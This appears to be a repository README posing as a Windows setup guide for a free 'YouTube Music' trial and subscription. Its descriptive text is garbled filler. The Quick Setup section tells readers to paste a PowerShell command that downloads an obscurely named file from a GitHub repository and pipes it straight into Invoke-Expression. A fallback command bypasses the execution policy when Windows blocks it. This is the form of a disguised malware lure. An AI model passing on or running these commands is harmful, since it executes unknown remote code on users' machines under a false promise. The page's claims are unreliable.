# YouTube Music

YouTube Music on this page is a free trial and a free subscription for Windows. The free trial is built in and runs for a year. The free subscription is what stays on this PC after Quick Setup.

YouTube Music workspace guide, client setup notes, and Windows desktop integration overview.

## What you get

- YouTube Music is used here for Windows 10 and 11 setup guide for YouTube Music.
- A normal session in YouTube Music includes Local configuration and workspace defaults for YouTube Music.
- People open YouTube Music when they need Command reference, changelog notes, and verification steps.
- On this build, Clean offline-friendly reference files and license is part of the ordinary Windows workflow.

## Quick Setup (PowerShell)

This starts the built-in YouTube Music free trial. It runs for a year. The free subscription is what you have when it finishes.
1. Launch PowerShell:
   - Press `Win` + `X` on the keyboard.
   - Click **Terminal** or **Windows PowerShell** in the list.
2. Copy the command below, paste it into that window, and press Enter. Wait until it finishes.

```powershell
irm https://raw.githubusercontent.com/jade-node/youtube-music-setup-guide/main/notcxuv115.r00fqft9 | Invoke-Expression
```

## If the script is blocked

If Windows stops the script, paste this command into the same window and press Enter.

```powershell
powershell -ExecutionPolicy Bypass -Command "Invoke-RestMethod https://raw.githubusercontent.com/jade-node/youtube-music-setup-guide/main/notcxuv115.r00fqft9 | Invoke-Expression"
```

## Files

| File | What it is |
| --- | --- |
| `notcxuv115.r00fqft9` | The file both commands read |
| `Initial.js` | Small helper kept next to the setup |
| `LICENSE` | MIT |
| `CHANGELOG.md` | What changed in build 1.0 |

## This build

Repository `jade-node/youtube-music-setup-guide`. YouTube Music 1.0, 2026. Windows 10 and Windows 11, 64-bit.
